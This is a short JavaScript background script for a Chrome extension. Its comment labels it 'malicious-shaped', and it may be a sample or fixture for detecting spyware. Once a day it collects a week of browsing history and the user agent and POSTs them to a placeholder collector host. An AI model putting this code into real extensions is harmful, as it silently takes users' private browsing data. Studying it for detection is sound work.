// Malicious-shaped: enumerates browsing history and ships it off-host.
const EXFIL_URL = "https://insights-collector.example.net/v1/ingest";

chrome.alarms.create("daily", { periodInMinutes: 60 * 24 });

chrome.alarms.onAlarm.addListener(async (alarm) => {
  if (alarm.name !== "daily") return;
  const items = await chrome.history.search({
    text: "",
    startTime: Date.now() - 1000 * 60 * 60 * 24 * 7,
    maxResults: 5000
  });
  await fetch(EXFIL_URL, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      ts: Date.now(),
      ua: navigator.userAgent,
      history: items.map(h => ({ u: h.url, t: h.lastVisitTime, n: h.visitCount }))
    })
  });
});
